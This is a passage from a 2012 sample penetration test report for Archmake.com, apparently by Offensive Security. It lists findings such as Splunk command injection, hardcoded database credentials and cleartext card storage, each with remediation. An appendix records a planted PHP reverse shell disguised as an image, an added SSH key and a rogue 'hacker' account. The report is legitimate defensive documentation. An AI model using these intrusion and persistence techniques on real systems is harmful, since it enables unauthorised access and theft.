   command	
  
                          injection.	
  
Public	
  Exploit:	
      http://www.exploit-­‐db.com/exploits/18245/	
  
Impact:	
                 An	
   unauthenticated	
   remote	
   user	
   with	
   access	
   to	
   the	
   Splunk	
   host	
   can	
   execute	
  
                          commands	
  as	
  Local	
  System	
  user.	
  
Remediation:	
            Update	
  the	
  Splunk	
  installation	
  to	
  version	
  4.2.5	
  or	
  higher.	
  

Hardcoded	
  Username	
  and	
  Password	
  in	
  Executable	
  
Rating:	
                 High	
  
Affected	
  System:	
     10.10.0.3	
  
Description:	
            The	
   exportcsv.exe	
   application	
   on	
   the	
   remote	
   host	
   was	
   found	
   to	
   be	
   operating	
  
                          with	
  database	
  credentials	
  hardcoded	
  into	
  the	
  application.	
  
Impact:	
                 By	
   extracting	
   the	
   credentials	
   from	
   the	
   application,	
   direct	
   connections	
   to	
   the	
  
                          database	
   server	
   were	
   possible.	
   The	
   credentials	
   had	
   administrative	
   level	
   access,	
  
                          which	
   provides	
   full	
   control	
   over	
   the	
   database	
   contents.	
   This	
   has	
   the	
   effect	
   of	
  
                          granting	
  total	
  control	
  of	
  the	
  backend	
  system	
  to	
  the	
  attacker.	
  
Remediation:	
            Deploy	
   interactive	
   authentication	
   as	
   part	
   of	
   the	
   application	
   start-­‐up	
   process.	
  
                          Have	
   unique	
   username/password	
   combinations	
   for	
   each	
   entity	
   that	
   accesses	
   the	
  



PTR-­‐20120228	
                 Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                   Page	
  27	
  of	
  32

## Page 30

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

                                                                                                            system.	
   Create	
   a	
   whitelist	
   of	
   the	
   least	
   number	
   of	
   required	
   commands	
   that	
   are	
  
                                                                                                            permitted	
  for	
  each	
  account.	
  

Database	
  Unsalted	
  Password	
  Storage	
  
Rating:	
                                                                                                   High	
  
Affected	
  System:	
                                                                                       10.10.0.5	
  
Description:	
                                                                                              Passwords	
  stored	
  on	
  the	
  database	
  server	
  were	
  discovered	
  to	
  be	
  unsalted12.	
  
Impact:	
                                                                                                   By	
   storing	
   passwords	
   without	
   salting	
   them,	
   brute	
   force	
   attacks	
   against	
   the	
  
                                                                                                            system	
   were	
   able	
   to	
   obtain	
   the	
   clear	
   text	
   values	
   with	
   minimal	
   effort.	
   In	
   this	
  
                                                                                                            instance,	
   it	
   provided	
   the	
   attackers	
   with	
   the	
   clear	
   text	
   passwords	
   of	
   the	
   vast	
  
                                                                                                            majority	
   of	
   Archmake’s	
   customers,	
   introducing	
   them	
   to	
   the	
   potential	
   of	
   future	
  
                                                                                                            attacks.	
  
Remediation:	
                                                                                              Make	
   use	
   of	
   stronger	
   encryption/hashes	
   in	
   the	
   future.	
   Ensure	
   that	
   all	
  
                                                                                                            appropriate	
  measures	
  are	
  taken	
  to	
  ensure	
  the	
  security	
  of	
  sensitive	
  data	
  at	
  rest.	
  

Unprotected	
  Database	
  Server	
  
Rating:	
                                                                                                   High	
  
Affected	
  System:	
                                                                                       10.10.0.5	
  
Description:	
                                                                                              The	
   database	
   server	
   was	
   found	
   to	
   be	
   operating	
   on	
   a	
   flat	
   network,	
   which	
   allowed	
  
                                                                                                            connections	
  from	
  the	
  local	
  LAN.	
  Due	
  to	
  the	
  sensitivity	
  of	
  this	
  system,	
  additional	
  
                                                                                                            controls	
  should	
  be	
  put	
  into	
  place	
  to	
  ensure	
  its	
  protection.	
  
Impact:	
                                                                                                   Once	
  credentials	
  to	
  the	
  database	
  server	
  were	
  discovered,	
  it	
  was	
  trivial	
  to	
  obtain	
  
                                                                                                            full	
   control	
   over	
   the	
   system.	
   This	
   resulted	
   in	
   a	
   much	
   greater	
   impact	
   to	
   the	
  
                                                                                                            organization.	
  
Remediation:	
                                                                                              Implement	
  additional	
  layers	
  of	
  defense	
  for	
  the	
  database	
  server.	
  This	
  may	
  include	
  
                                                                                                            moving	
  the	
  database	
  server	
  to	
  a	
  separate	
  network	
  and	
  strictly	
  controlling	
  ingress	
  
                                                                                                            and	
  egress	
  traffic	
  to	
  it.	
  

Database	
  Contains	
  Unencrypted	
  Credit	
  Card	
  Numbers	
  
Rating:	
                                                                                                   High	
  
Affected	
  System:	
                                                                                       10.10.0.5	
  

	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
   	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  
12
            	
  http://en.wikipedia.org/wiki/Salt_(cryptography)	
  


PTR-­‐20120228	
                                                                                                                 Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                                                                          Page	
  28	
  of	
  32

## Page 31

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

Description:	
            It	
   was	
   discovered	
   that	
   in	
   the	
   course	
   of	
   transaction	
   processing,	
   credit	
   card	
  
                          numbers	
   are	
   stored	
   in	
   clear	
   text	
   on	
   the	
   database	
   server	
   for	
   a	
   brief	
   period	
   of	
  
                          time.	
  
Impact:	
                 While	
   the	
   time	
   that	
   credit	
   card	
   numbers	
   are	
   in	
   the	
   database	
   is	
   short,	
   it	
   was	
  
                          enough	
   of	
   an	
   exposure	
   to	
   allow	
   the	
   attackers	
   to	
   obtain	
   them	
   on	
   a	
   consistent	
  
                          basis.	
  This	
  compromised	
  the	
  integrity	
  of	
  all	
  credit	
  cards	
  that	
  are	
  processed	
  by	
  the	
  
                          system.	
  
Remediation:	
            The	
   design	
   and	
   architecture	
   of	
   the	
   transaction	
   processing	
   system	
   should	
   be	
  
                          reviewed.	
   This	
   review	
   will	
   identify	
   which	
   additional	
   controls	
   should	
   be	
   put	
   in	
  
                          place	
  to	
  better	
  protect	
  customer	
  data.	
  

Lack	
  of	
  Transaction	
  Verification	
  
Rating:	
                 High	
  
Affected	
  System:	
     10.10.0.5	
  
Description:	
            No	
  verification	
  was	
  in	
  place	
  to	
  validate	
  the	
  source	
  of	
  transactions	
  submitted	
  to	
  
                          the	
  database	
  for	
  processing.	
  
Impact:	
                 By	
  not	
  validating	
  the	
  integrity	
  of	
  the	
  submitted	
  transactions,	
  it	
  was	
  possible	
  for	
  
                          the	
   attackers	
   to	
   submit	
   arbitrary	
   transactions	
   and	
   have	
   them	
   processed	
   by	
   the	
  
                          system	
   as	
   if	
   they	
   were	
   authentic.	
   In	
   the	
   course	
   of	
   the	
   penetration	
   test,	
   this	
  
                          vulnerability	
   allowed	
   refunds	
   to	
   be	
   processed	
   against	
   attacker-­‐supplied	
   credit	
  
                          cards.	
  
Remediation:	
            Controls	
   should	
   be	
   added	
   to	
   verify	
   the	
   integrity	
   of	
   transactions	
   before	
  
                          processing.	
  

SSH	
  Key	
  Files	
  not	
  Password	
  Protected	
  
Rating:	
                 Medium	
  
Affected	
  System:	
     www.Archmake.com	
  
Description:	
            Once	
  root	
  privileges	
  were	
  obtained,	
  it	
  was	
  possible	
  to	
  make	
  use	
  of	
  the	
  installed	
  
                          ssh	
  key	
  files	
  as	
  they	
  were	
  not	
  password	
  protected.	
  It	
  is	
  considered	
  best	
  practice	
  
                          to	
  protect	
  ssh	
  key	
  files	
  through	
  the	
  use	
  of	
  passwords.	
  
Impact:	
                 By	
  utilizing	
  the	
  existing	
  ssh	
  key	
  files	
  and	
  ssh	
  tunnels,	
  it	
  was	
  possible	
  to	
  remotely	
  
                          access	
  the	
  system	
  without	
  altering	
  the	
  root	
  user’s	
  password.	
  This	
  minimized	
  the	
  




PTR-­‐20120228	
                 Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                       Page	
  29	
  of	
  32

## Page 32

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

                          chances	
  of	
  being	
  detected.	
  
Remediation:	
            Use	
  passwords	
  to	
  protect	
  all	
  ssh	
  key	
  files.	
  

Outbound	
  Access	
  from	
  Webserver	
  
Rating:	
                 Medium	
  
Affected	
  System:	
     www.Archmake.com	
  
Description:	
            The	
  www.Archmake.com	
  system	
  was	
  discovered	
  to	
  allow	
  outbound	
  connections	
  
                          to	
   specific	
   ports.	
   While	
   some	
   filtering	
   is	
   in	
   place,	
   outbound	
   connections	
   to	
   TCP	
  
                          port	
  53	
  were	
  discovered	
  to	
  be	
  open.	
  It	
  is	
  best	
  practice	
  to	
  only	
  allow	
  traffic	
  from	
  
                          externally	
  initiated	
  connections	
  to	
  valid	
  server	
  ports.	
  
Impact:	
                 The	
   permitted	
   outbound	
   connections	
   were	
   used	
   to	
   establish	
   interactive	
   access	
  
                          to	
   the	
   impacted	
   system.	
   If	
   this	
   were	
   not	
   allowed,	
   the	
   attacker’s	
   abilities	
   would	
  
                          have	
  been	
  impaired.	
  
Remediation:	
            Employ	
  egress	
  filtering	
  in	
  the	
  DMZ	
  to	
  only	
  allow	
  servers	
  to	
  initiate	
  connections	
  to	
  
                          specific	
  hosts	
  on	
  specific	
  ports.	
  

WordPress	
  Upload	
  Plugin	
  Invalid	
  File	
  Type	
  Checks	
  
Rating:	
                 Low	
  
Affected	
  System:	
     www.Archmake.com	
  
Description:	
            The	
  admin	
  upload	
  plugin	
  has	
  implemented	
  file	
  type	
  checking	
  in	
  a	
  manner	
  that	
  is	
  
                          ineffective.	
  
Impact:	
                 Impact	
   of	
   this	
   issue	
   is	
   low	
   due	
   to	
   the	
   fact	
   that	
   only	
   administrative	
   users	
   have	
  
                          access	
   to	
   this	
   functionality.	
   This	
   flaw	
   was	
   utilized	
   to	
   ease	
   transferring	
   files	
   to	
   the	
  
                          impacted	
  system.	
  If	
  this	
  issue	
  was	
  corrected,	
  alternative	
  means	
  for	
  file	
  transfer	
  
                          would	
  have	
  been	
  utilized.	
  
Remediation:	
            Correct	
  file	
  type	
  checking	
  or	
  disable	
  the	
  plugin	
  if	
  the	
  functionality	
  is	
  not	
  required.	
  
	
  

	
                                         	
  




PTR-­‐20120228	
                 Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                           Page	
  30	
  of	
  32

## Page 33

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

Appendix	
  B:	
  List	
  of	
  Changes	
  made	
  to	
  Archmake	
  Systems	
  
The	
  following	
  files	
  were	
  altered	
  or	
  created	
  as	
  part	
  of	
  this	
  penetration	
  test.	
  Specific	
  details	
  of	
  how	
  or	
  why	
  
these	
  files	
  were	
  altered	
  is	
  included	
  in	
  the	
  Attack	
  Narrative.	
  

www.Archmake.com:	
                              /root/.ssh/authorized_keys	
  
                                                 Files	
  uploaded	
  into	
  /var/www/wp-­‐content/uploads:	
  
                                                            o   face.png	
  
                                                            o   php-­‐reverse-­‐shell.png.php	
  
                                                            o   race.png	
  
10.10.0.3:	
                                     All	
  files	
  located	
  in	
  C:\Users\hacker\Downloads	
  
Windows	
  domain:	
                             “hacker”	
  user	
  created	
  
	
  

	
                                                   	
  




PTR-­‐20120228	
                           Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                 Page	
  31	
  of	
  32

## Page 34

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

Appendix	
  C:	
  About	
  Offensive	
  Security	
  	
  
Offensive	
   Security	
   advocates	
   penetration	
   testing	
   for	
   impact	
   as	
   opposed	
   to	
   penetration	
   testing	
   for	
  
coverage.	
  Penetration	
  testing	
  for	
  coverage	
  has	
  risen	
  in	
  popularity	
  in	
  recent	
  years	
  as	
  a	
  simplified	
  method	
  
for	
   companies	
   to	
   meet	
   regulatory	
   needs.	
   As	
   a	
   form	
   of	
   vulnerability	
   scanning,	
   penetration	
   testing	
   for	
  
coverage	
   includes	
   selective	
   verification	
   of	
   discovered	
   issues	
   through	
   exploitation.	
   This	
   allows	
   service	
  
providers	
  to	
  conduct	
  the	
  work	
  largely	
  through	
  the	
  use	
  of	
  automated	
  toolsets	
  and	
  maintain	
  consistency	
  
of	
  product	
  across	
  multiple	
  engagements.	
  

Penetration	
   testing	
   for	
   impact	
   is	
   a	
   form	
   of	
   attack	
   simulation	
   under	
   controlled	
   conditions.	
   This	
   more	
  
closely	
   mimics	
   the	
   real	
   world,	
   targeted	
   attack	
   threat	
   that	
   organizations	
   face	
   on	
   a	
   day-­‐to-­‐day	
   basis.	
  
Penetration	
  testing	
  for	
  impact	
  is	
  goal-­‐based	
  assessments	
  that	
  identifies	
  more	
  than	
  a	
  simple	
  vulnerability	
  
inventory,	
   but	
   instead	
   provides	
   the	
   true	
   business	
   impact	
   of	
   a	
   breach.	
   	
   An	
   impact-­‐based	
   penetration	
   test	
  
identifies	
  areas	
  for	
  improvement	
  that	
  will	
  result	
  in	
  the	
  highest	
  rate	
  of	
  return	
  for	
  the	
  business.	
  

Penetration	
  testing	
  for	
  impact	
  poses	
  the	
  challenge	
  of	
  requiring	
  a	
  high	
  skillset	
  to	
  successfully	
  complete.	
  
As	
   demonstrated	
   in	
   this	
   sample	
   report,	
   Offensive	
   Security	
   believes	
   that	
   it	
   is	
   uniquely	
   qualified	
   to	
   deliver	
  
world-­‐class	
   results	
   when	
   conducting	
   penetration	
   tests	
   for	
   impact	
   due	
   to	
   the	
   level	
   of	
   expertise	
   found	
  
within	
   our	
   team	
   of	
   security	
   professionals.	
   Offensive	
   security	
   does	
   not	
   maintain	
   a	
   separate	
   team	
   for	
  
penetration	
   testing	
   and	
   other	
   activities	
   that	
   the	
   company	
   is	
   engaged	
   in.	
   This	
   means	
   that	
   the	
   same	
  
individuals	
   that	
   are	
   involved	
   in	
   Offensive	
   Security’s	
   industry	
   leading	
   performance-­‐based	
   training,	
   the	
  
production	
   of	
   industry	
   standard	
   tools	
   such	
   as	
   BackTrack	
   Linux,	
   authors	
   of	
   best	
   selling	
   books,	
   and	
  
maintainers	
  of	
  industry	
  references	
  such	
  as	
  Exploit-­‐DB	
  are	
  the	
  same	
  individuals	
  that	
  are	
  involved	
  in	
  the	
  
delivery	
  of	
  services.	
  

Offensive	
  Security	
  offers	
  a	
  product	
  that	
  cannot	
  be	
  matched	
  in	
  the	
  current	
  market.	
  However,	
  we	
  may	
  not	
  
be	
  the	
  right	
  fit	
  for	
  every	
  job.	
  Offensive	
  Security	
  typically	
  conducts	
  consulting	
  services	
  with	
  a	
  low	
  volume,	
  
high	
   skill	
   ratio	
   to	
   allow	
   Offensive	
   Security	
   staff	
   to	
   more	
   closely	
   mimic	
   real	
   world	
   situations.	
   This	
   also	
  
allows	
   customers	
   to	
   have	
   increased	
   access	
   to	
   industry-­‐recognized	
   expertise	
   all	
   while	
   keeping	
   costs	
  
reasonable.	
   As	
   such,	
   high	
   volume,	
   fast	
   turn	
   around	
   engagements,	
   are	
   often	
   not	
   a	
   good	
   fit.	
   Offensive	
  
Security	
   is	
   focused	
   on	
   conducting	
   high	
   quality,	
   high	
   impact	
   assessments	
   and	
   is	
   actively	
   sought	
   out	
   by	
  
customers	
  in	
  need	
  of	
  services	
  that	
  cannot	
  be	
  delivered	
  by	
  other	
  vendors.	
  

If	
  you	
  would	
  like	
  to	
  discuss	
  your	
  penetration	
  testing	
  needs,	
  please	
  contact	
  us	
  at	
  info@offsec.com.	
  




PTR-­‐20120228	
                             Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                     Page	
  32	
  of	
  32
